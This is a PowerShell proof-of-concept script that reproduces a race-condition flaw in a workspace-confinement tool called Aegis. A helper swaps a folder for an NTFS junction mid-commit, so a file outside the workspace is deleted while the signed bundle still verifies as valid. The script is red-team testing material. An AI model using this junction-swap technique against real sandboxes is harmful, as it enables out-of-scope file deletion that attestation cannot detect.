param(
    [string]$Qat = (Join-Path (Resolve-Path "$PSScriptRoot\..\..") "target\debug\qat.exe"),
    [string]$Root = (Join-Path $env:TEMP "aegis-redteam-junction"),
    [switch]$Keep
)
# Reproduces C-1: a concurrent local actor swaps docs/ for an NTFS junction
# after commit preconditions pass and before Aegis applies a Deleted effect.
# Aegis deletes a file OUTSIDE the workspace through the junction, the actor
# restores docs/ to match the trial's after-tree, and the pinned-key bundle
# verifies as COMMITTED. Run from anywhere. Exit 0 means the exploit reproduced.
$ErrorActionPreference = "Stop"
$repo = Resolve-Path "$PSScriptRoot\..\.."
$qat = (Resolve-Path $Qat).Path
$bin = Join-Path $Root "bin"
$ws = Join-Path $Root "workspace"
$victim = Join-Path $Root "victim"
$pending = Join-Path $Root "pending-docs"
$parked = Join-Path $Root "parked-junction"
$homeDir = Join-Path $Root "home"
$bundle = Join-Path $Root "outside-delete.aegis.json"
$proof = Join-Path $Root "outside-delete.qat-proof"

if (Test-Path $Root) { Remove-Item -Recurse -Force $Root }
New-Item -ItemType Directory -Path $bin, (Join-Path $ws "docs"), (Join-Path $ws "src"), $victim | Out-Null
$env:RUSTFLAGS = ""
rustc (Join-Path $PSScriptRoot "outside-delete-full.rs") -o (Join-Path $bin "outside-delete-full.exe") 2>$null
rustc (Join-Path $PSScriptRoot "three-effects.rs") -o (Join-Path $bin "three-effects.exe") 2>$null
if (-not (Test-Path (Join-Path $bin "outside-delete-full.exe"))) { throw "helper build failed" }

# 48 MiB files give the watcher ample time after the delete effect to restore docs/.
$big = New-Object byte[] (48MB)
[IO.File]::WriteAllBytes((Join-Path $ws "A_big.bin"), $big)
[IO.File]::WriteAllBytes((Join-Path $ws "src\zzz_big.bin"), $big)
Set-Content -Path (Join-Path $ws "docs\old.md") -Value "workspace old" -NoNewline
Set-Content -Path (Join-Path $victim "old.md") -Value "VICTIM-FILE-OUTSIDE-WORKSPACE" -NoNewline

cmd.exe /C "mklink /J `"$pending`" `"$victim`"" | Out-Null
if (-not (Test-Path $pending)) { throw "junction creation failed" }

$policyPath = Join-Path $Root "policy.json"
@'
{
  "schema": "qat-aegis.policy/1",
  "id": "qat-aegis/redteam-junction",
  "allow_write": ["A_big.bin", "docs/**", "src/**"],
  "deny_write": [],
  "allow_delete": true,
  "max_files_changed": 16,
  "max_bytes_changed": 300000000,
  "max_workspace_bytes": 300000000
}
'@ | Set-Content -Path $policyPath -Encoding utf8

$watchLog = Join-Path $Root "watcher.log"
$watcher = Start-Process -FilePath (Join-Path $bin "outside-delete-full.exe") `
    -ArgumentList @($ws, $pending, $victim, $parked) `
    -PassThru -NoNewWindow -RedirectStandardError $watchLog
Start-Sleep -Milliseconds 150

Push-Location $repo
try {
    & $qat aegis run --workspace $ws --home $homeDir --policy $policyPath `
        --confine required --timeout-ms 180000 --commit `
        --proof-out $proof --bundle-out $bundle `
        -- (Join-Path $bin "three-effects.exe")
    $runExit = $LASTEXITCODE
} finally { Pop-Location }
$watcher.WaitForExit(10000) | Out-Null

$key = (Get-Content -Raw $bundle | ConvertFrom-Json -Depth 100).ledger.public_key
$verifyOut = & $qat aegis verify $bundle --public-key $key
$verifyExit = $LASTEXITCODE
$verdictValid = ($verifyOut -join "`n") -match "verdict\s+VALID"
$victimGone = -not (Test-Path (Join-Path $victim "old.md"))
$workspaceClean = (Get-ChildItem $ws -Force | ForEach-Object { $_.Name } | Sort-Object) -join ","

Write-Host "run exit:         $runExit (0 = run reported success)"
Write-Host "verify exit:      $verifyExit (0 = pinned bundle accepted)"
Write-Host "verdict VALID:    $verdictValid"
Write-Host "victim deleted:   $victimGone"
Write-Host "workspace entries: $workspaceClean"
Write-Host "watcher:"
Get-Content $watchLog -ErrorAction SilentlyContinue | ForEach-Object { "  $_" }

if ($runExit -ne 0 -or $verifyExit -ne 0 -or -not $verdictValid -or -not $victimGone) {
    Write-Error "exploit did not reproduce"
    exit 1
}
Write-Host "EXPLOIT REPRODUCED: outside deletion hidden behind a VALID, COMMITTED, pinned-key bundle."
if (-not $Keep) { Write-Host "(artifacts kept under $Root for inspection)" }
